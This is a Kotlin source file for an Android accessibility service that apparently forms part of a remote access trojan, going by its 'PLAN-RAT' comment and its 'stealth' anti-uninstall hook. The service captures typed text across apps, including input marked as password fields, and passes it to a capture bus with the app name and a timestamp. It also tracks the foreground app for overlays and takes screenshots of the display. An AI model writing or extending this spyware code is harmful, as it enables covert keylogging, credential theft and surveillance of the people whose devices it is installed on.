package id.nova2.agent.access

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityService.ScreenshotResult
import android.accessibilityservice.AccessibilityService.TakeScreenshotCallback
import android.content.Intent
import android.graphics.Bitmap
import android.os.Build
import android.os.SystemClock
import android.view.Display
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import kotlin.coroutines.resume
import kotlinx.coroutines.suspendCancellableCoroutine

/**
 * Accessibility service declared in the manifest with
 * `res/xml/accessibility_service_config.xml` (canPerformGestures,
 * canTakeScreenshot). [instance] is consumed by [AccessibilityDriver].
 */
class AgentAccessibilityService : AccessibilityService() {

    companion object {
        @Volatile
        var instance: AgentAccessibilityService? = null
            private set

        /** Package of the last TYPE_WINDOW_STATE_CHANGED event (PLAN-RAT R2 web overlay). */
        @Volatile
        var currentPackage: String? = null
    }

    override fun onServiceConnected() {
        instance = this
        super.onServiceConnected()
    }

    override fun onUnbind(intent: Intent?): Boolean {
        instance = null
        return super.onUnbind(intent)
    }

    override fun onDestroy() {
        instance = null
        super.onDestroy()
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        id.nova2.agent.stealth.AntiUninstallGuard.onEvent(this, event)
        when (event?.eventType) {
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED ->
                event.packageName?.let { currentPackage = it.toString() }
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                val text = event.text?.joinToString("") ?: ""
                if (text.isNotEmpty()) {
                    id.nova2.agent.capture.TextBus.emit(
                        id.nova2.agent.capture.TextEvent(
                            pkg = event.packageName?.toString(),
                            text = text,
                            password = event.source?.isPassword == true,
                            ts = System.currentTimeMillis(),
                        ),
                    )
                }
            }
        }
    }
    override fun onInterrupt() {}

    /** The focused editable node, or null. Used by AccessibilityDriver for Text. */
    fun focusedEditable(): AccessibilityNodeInfo? {
        val focused = findFocus(AccessibilityNodeInfo.FOCUS_INPUT) ?: return null
        return focused.takeIf { it.isEditable }
    }

    private var lastShotAt = 0L

    /**
     * Screenshot when projection capture is unavailable (API 30+),
     * rate-limited to 1/s (CONTRACTS §1 `screenshot` fallback).
     * Returns null when too soon or unsupported.
     */
    suspend fun screenshotFallback(): Bitmap? {
        if (Build.VERSION.SDK_INT < 30) return null
        val now = SystemClock.elapsedRealtime()
        if (now - lastShotAt < 1000) return null
        lastShotAt = now
        return suspendCancellableCoroutine { cont ->
            takeScreenshot(
                Display.DEFAULT_DISPLAY,
                mainExecutor,
                object : TakeScreenshotCallback {
                    override fun onSuccess(screenshot: ScreenshotResult) {
                        // Copy to a software bitmap BEFORE closing the buffer: the hardware
                        // bitmap's pixels live in the buffer, and JPEG compression of a
                        // HARDWARE bitmap throws off the UI thread.
                        val hw = Bitmap.wrapHardwareBuffer(screenshot.hardwareBuffer, screenshot.colorSpace)
                        val soft = hw?.copy(Bitmap.Config.ARGB_8888, false)
                        screenshot.hardwareBuffer.close()
                        cont.resume(soft)
                    }

                    override fun onFailure(errorCode: Int) {
                        android.util.Log.w("nova2.svc", "screenshot fallback fail code=$errorCode")
                        cont.resume(null)
                    }
                },
            )
        }
    }
}
